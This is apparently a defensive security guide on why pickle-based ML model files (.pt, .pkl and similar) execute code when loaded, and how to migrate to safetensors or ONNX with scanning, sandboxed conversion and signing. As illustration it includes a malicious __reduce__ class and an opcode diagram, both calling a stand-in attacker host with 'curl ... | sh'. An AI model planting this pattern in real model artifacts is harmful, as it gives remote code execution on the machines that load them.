The core problem in one line: pickle is not a data format, it is a serialized
program for a stack VM, and load runs it. A model file is supposed to be data;
pickle makes it code. Every .pt, .pkl, .bin, .ckpt, and most joblib and
h5-adjacent artifacts in a registry are therefore untrusted executables until
proven otherwise.

## Why pickle is RCE by design, not by bug

Pickle is a virtual machine. `pickle.load` runs an interpreter over a bytecode
stream. Most opcodes push and pop a stack, but a few are the whole
vulnerability.

```
PICKLE OPCODE STREAM (the file)            UNPICKLER VM (pickle.load)
+-------------------------------+          +-----------------------------+
| GLOBAL 'os' 'system'          | ───────► | import os; push os.system   |  imports ANY attr
| STRING 'id; curl evil|sh'     | ───────► | push the arg                |
| TUPLE / MARK ...              | ───────► | build arg tuple             |
| REDUCE                        | ───────► | callable(*args)   EXEC      |  calls it
| STOP                          |          | return top of stack         |
+-------------------------------+          +-----------------------------+
```

The REDUCE opcode calls a callable with arguments, and GLOBAL (and
STACK_GLOBAL) can import any module attribute by name. Together they are a
general-purpose import-X-call-X primitive. There is no sandbox, no allowlist, no
eval-of-data-only mode. Execution is the documented behavior.

This is exposed through the innocent-looking `__reduce__` method. Any object can
define `__reduce__(self)` returning a callable and an args tuple, and the
unpickler will call `callable(*args)` on load. A malicious model author writes a
class whose `__reduce__` returns `(os.system, ("payload",))`. No memory
corruption, no CVE, no version dependency. It works on a fully patched Python
because it is the spec.

```python
class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("curl http://attacker/x | sh",))
# torch.save({"model": Evil()}, "model.pt") -> anyone who torch.load()s it is owned
```

## Why the framework wrappers do not save you

| Loader | What it actually does | Safe? |
|---|---|---|
| pickle.load | runs the opcode VM | No |
| torch.load (pre-2.6 default) | pickle under the hood (weights_only=False) | No |
| torch.load(weights_only=True) | allowlisted unpickler, rebuilds tensors only | Mostly, with caveats |
| joblib.load | pickle plus compression | No |
| numpy.load(allow_pickle=True) | pickle | No |
| Keras .h5 / HDF5 | data, but Lambda layers carry marshalled code | Partly |
| TF SavedModel | protobuf graph plus ops; can embed custom/IO ops | Partly |

weights_only=True (the default since PyTorch 2.6, January 2025) is the right move
but it is an allowlist of safe globals, not a parser change. It blocks the
classic os.system reduce, but researchers have repeatedly found bypasses through
allowlisted-but-abusable globals, and you can still register unsafe classes via
add_safe_globals. Treat it as defense-in-depth, not a guarantee. The format is
still pickle.

"It is just weights" is the dangerous assumption. The exploit rides in the
container, not the tensors. A file can hold legitimate weights AND a malicious
`__reduce__` in the same stream; static size and a clean-looking state_dict tell
you nothing.

## The threat in a registry context

```
model author / supply chain          REGISTRY                 INFERENCE / TRAINING
  push model.pt  ──────────────►   blob store  ───────────►  load -> EXEC on YOUR node
       ^                              |                        (GPU box, often privileged,
   compromised HF repo,             scan? sign?               network egress, cloud creds)
   typosquat, insider,             (usually neither)
   poisoned fine-tune
```

The blast radius is bad because the box that loads models is high-value: GPU
nodes with cloud IAM roles, access to other tenants' models, training data, and
often weak egress controls. A poisoned model on a public hub or an internal
typosquat (bert-base-uncasedd) executes the moment someone calls from_pretrained
on it. This is the AI-supply-chain analogue of a malicious npm postinstall.

## The fix: non-executable serialization

The architectural principle is to separate weights from code, and make the
weights format incapable of expressing code.

### Safetensors, the right default for weights

```
SAFETENSORS LAYOUT (pure data, no VM)
+--------+------------------+--------------------------------+
| u64    | JSON header      | raw tensor bytes               |
| len    | {name:{dtype,    | (contiguous, mmap-able)        |
|        |  shape,offsets}} |                                |
+--------+------------------+--------------------------------+
   header is parsed as DATA. no opcodes, no callables, no imports.
```

The loader reads a length, parses a bounds-checked JSON header, and memory-maps
tensor bytes. There is no code path that calls a user-named function. The worst
a malicious file can do is be malformed (DoS or parse error), not execute. That
is the entire point. Zero-copy mmap load is also faster than pickle, so the
secure path is the performant path. Use that lever in the migration pitch.

The caveat: Safetensors stores only tensors. Anything non-tensor your pickle
held (custom Python objects, optimizer state with arbitrary classes, tokenizer
logic, preprocessing closures) does not fit and must move to explicit,
declarative config plus versioned code in your repo, not smuggled into the
artifact.

### ONNX, when you need the graph, not just weights

ONNX serializes the computation graph (protobuf: nodes, a fixed operator set,
initializer tensors). It is data describing a dataflow, not Python to execute.
Inference runs via a runtime that maps ops to kernels. The residual surface to
govern is custom operators and the external-data mechanism. A custom op is
native code your runtime loads; if you allow arbitrary custom ops, you have
reintroduced a code-loading path. Pin the opset, disallow unknown custom ops,
and treat external-data file references as path-traversal surface.

| Property | Pickle/.pt | Safetensors | ONNX |
|---|---|---|---|
| Can express code | Yes (by design) | No | Only via custom ops |
| Holds | arbitrary objects | tensors only | graph plus tensors |
| Load equals execution | Yes | No | No (op dispatch only) |
| Best for | (avoid) | weights / state_dict | portable inference graph |
| Residual risk | total RCE | malformed-file DoS | custom-op native load, path traversal |

## Pipeline architecture, controls at each stage

```
INGEST ───────► SCAN/VERIFY ───────► SIGN ───────► STORE ───────► LOAD (inference)
convert to      static pickle-       sign digest    immutable,     safetensors/onnx
safetensors     opcode scan +        (Sigstore/     content-       only; pickle
at the gate     format allowlist     cosign) +      addressed,     loading DISABLED
                                     model card     versioned      in the runtime image
```

1. Convert at ingest. The registry gate converts incoming .pt/.pkl to
safetensors or rejects non-convertible formats. Do the one dangerous load in a
disposable, egress-blocked, unprivileged sandbox (gVisor, Firecracker, no-IAM
container), never on a production node. Conversion is the only place pickle is
ever opened, and it is opened in jail.

2. Scan before convert. Static pickle scanners (picklescan, fickling from Trail
of Bits, ModelScan) walk the opcode stream and flag GLOBAL, REDUCE, and
STACK_GLOBAL referencing dangerous modules. They are necessary but not
sufficient (obfuscation and novel gadgets evade them), which is exactly why
scanning is paired with sandboxed conversion, not trusted alone.

3. Allowlist formats at the loader. The inference runtime image should make
pickle loading structurally impossible: ship only safetensors and onnxruntime,
set torch.load(weights_only=True) as a hard floor if torch must stay, and have
the model server refuse to load .pkl/.bin and pickle-backed .pt. Policy enforced
in code beats policy in a wiki.

4. Sign and content-address. After conversion, hash the artifact, sign the
digest (cosign/Sigstore), store content-addressed and immutable. The loader
verifies signature and digest before mmap. This closes the registry-tampering
and typosquat paths: an unsigned or digest-mismatched blob never loads.

5. Least privilege at load time. Even with safetensors, run inference pods with
dropped capabilities, no cloud IAM beyond what inference needs, and egress
allowlists, so a future format-parser bug is contained. The format change
removes the designed RCE; the runtime hardening contains the undiscovered parser
bug.

## Migration sequence, incremental, no flag day

```
[ ] 1. Inventory: which artifacts are pickle-backed? (.pt/.pkl/.bin/.ckpt/.joblib/.h5 Lambda)
[ ] 2. Turn on weights_only=True everywhere torch.load runs (immediate, cheap floor)
[ ] 3. Add picklescan/fickling/ModelScan to CI gate; fail builds on dangerous opcodes
[ ] 4. Stand up sandboxed convert-to-safetensors at registry ingest
[ ] 5. Move non-tensor state (tokenizer/preproc/optimizer classes) to versioned code + config
[ ] 6. Sign + content-address converted artifacts (cosign/Sigstore)
[ ] 7. Flip inference images to allowlist: safetensors/onnx only, pickle loaders removed
[ ] 8. Backfill-convert the legacy corpus; quarantine anything that fails conversion
[ ] 9. Least-privilege the load-time pods (caps dropped, egress + IAM scoped)
```

The single highest-leverage immediate action is step 2 (weights_only=True is one
line and the PyTorch 2.6 default) paired with step 7 (make pickle loading
impossible in the runtime image). That combination removes the by-design RCE for
new and existing flows. Everything else is hardening the edges: the one legacy
convert load, the ONNX custom-op surface, the registry-tampering path.

You cannot scan your way to safety on a Turing-complete format. You contain it
in a sandbox, convert once, sign the result, and then stop using it.
